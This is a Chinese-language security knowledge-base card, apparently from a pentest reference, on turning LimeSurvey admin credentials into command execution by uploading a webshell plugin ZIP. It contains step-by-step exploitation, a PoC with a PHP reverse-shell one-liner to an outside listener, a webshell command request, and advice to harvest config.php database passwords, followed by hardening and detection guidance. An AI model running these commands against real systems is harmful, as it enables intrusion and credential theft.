---
id: web-php-rce-limesurvey-admin-plugin-install-webshell
title: LimeSurvey 后台插件安装上传 ZIP 插件落地 PHP webshell：管理员凭据到手后的 RCE
type: scenario
domain: web
path: web/php/rce
technique: limesurvey-admin-plugin-install-webshell
tags:
- php
- limesurvey
- cms
- rce
- plugin-upload
- webshell
- authenticated
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-13'
verification:
  verified_by: V1098
  verified_at: '2026-12-13T00:43:31+08:00'
  notes: 已对照原文全文及31张图核对；ralph后台登录图17、插件webshell console.py图19、反弹www-data图20、config.php口令图21均与卡内步骤一致，无比赛名
url: /docs/web/php/rce/web-php-rce-limesurvey-admin-plugin-install-webshell/
draft: false
kb_aliases:
- LimeSurvey 插件 RCE
- LimeSurvey webshell plugin
- 扩展管理器上传 zip
- console.py 驱动 webshell
- LimeSurvey 后台 get shell
---

## 一句话结论

拿到 LimeSurvey 管理员账号后，可以在后台“扩展/插件管理”中上传并激活一个 ZIP 插件，插件包内的 PHP 文件会被解压到 Web 可访问的插件目录并由 PHP 解析；访问插件入口传入命令参数即可执行任意系统命令（也可直接用公开的 webshell 插件脚本 `console.py` 驱动），把管理员权限稳定升级为 Web 进程（通常是 www-data）的命令执行。

## 原理

- LimeSurvey 的插件机制允许管理员通过后台安装扩展：上传 ZIP 后，服务端把包解压到 `upload/plugins/<plugin-name>/`，插件目录中的 PHP 文件可被 Web 直接访问并由 PHP 执行。
- 插件安装/激活没有代码签名或沙箱隔离：只要 ZIP 结构符合插件规范（含插件入口与 `config.xml` 元数据），其中的任意 PHP 代码都会随请求执行。管理员在 LimeSurvey 中本来就拥有安装扩展的权限，因此“管理员”等价于“代码执行”。
- 公开的 webshell 插件把命令执行封装成固定入口（如 `?action=exec&cmd=...`）；`console.py` 只是按插件路径发送请求的客户端，路径或插件名不同时需要相应修改。
- 目标可能周期性清理插件目录中的后门文件，因此上传/激活后要尽快建立反弹 shell，避免文件被清理导致操作中断。

## 触发条件

- 已获得 LimeSurvey 管理员账户（弱口令、复用口令、数据库备份/配置泄露等途径）。
- 后台插件管理功能开启，上传目录允许 PHP 解析（默认部署常满足）。
- 攻击者能构造或获取一个符合 LimeSurvey 插件结构的 ZIP 包。

## 利用步骤

1. 使用管理员凭据登录 `/index.php/admin/authentication/sa/login`。
2. 进入扩展/插件管理，上传包含 webshell PHP 文件的插件 ZIP，随后安装并激活插件。
3. 访问插件在 `upload/plugins/` 下的入口文件，用 `action=exec&cmd=id` 之类的参数验证命令执行；或运行公开 exploit 的 `console.py -t http://<target>` 获得交互式 webshell。
4. 通过 webshell 执行反弹 shell（如 `php -r '$sock=fsockopen("<ip>",<port>);shell_exec("sh <&3 >&3 2>&3");'`），在监听端接收 www-data shell。
5. 快速收集配置（如 `application/config/config.php` 中的数据库口令）用于横向/提权，并清理上传的插件文件。

## PoC

```bash
# 公开 webshell 插件自带的控制端（插件路径/命名不同时改 console.py）
./console.py -t http://take-survey.example.com
[webshell]> id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

# 反弹 shell
[webshell]> php -r '$sock=fsockopen("10.0.0.5",8888);shell_exec("sh <&3 >&3 2>&3");'
```

```text
# 直连插件入口的等价请求（参数名以插件实现为准）
GET /upload/plugins/<plugin>/<shell>.php?action=exec&cmd=id HTTP/1.1
Cookie: <LimeSurvey admin session>
```

## 变体与关联

- 变体：插件上传被禁用时，可尝试主题/模板编辑器、语言文件、数据库备份/恢复等后台功能写文件；本质都是“管理员可控内容 → Web 目录 php 执行”。
- 变体：其他 PHP 应用的插件/模板 ZIP 上传，如 `web-php-rce-hybbs-admin-template-plugin-zip-upload-unzip-webshell`。
- 关联：[[pentest-privilege-escalation-credential-file-harvesting]]（拿到 Web 权限后从 `config.php`/`database.yml` 收集数据库与 SSH 凭据）。
- 边界：插件管理器关闭、上传目录禁止 PHP 执行（`php_admin_flag engine off`）或部署了文件完整性校验时不成立；插件包结构不符合 LimeSurvey 规范时安装会失败。

## 检测与防御

- 加固：限制管理员数量与来源 IP；生产环境关闭插件安装或改为离线审批；`upload/plugins` 目录禁止 PHP 执行；启用文件完整性监控与恶意文件扫描。
- 检测：后台登录异常（新 IP、短时间多次失败）；`upload/plugins` 下出现新 PHP 文件；插件安装/激活操作与随后对插件路径的 `cmd`/`action` 参数请求；Web 进程派生的 `sh`/`php -r` 子进程和外连。
- 响应：删除恶意插件、重置管理员凭据、审计同一凭据在其他系统中的复用情况。
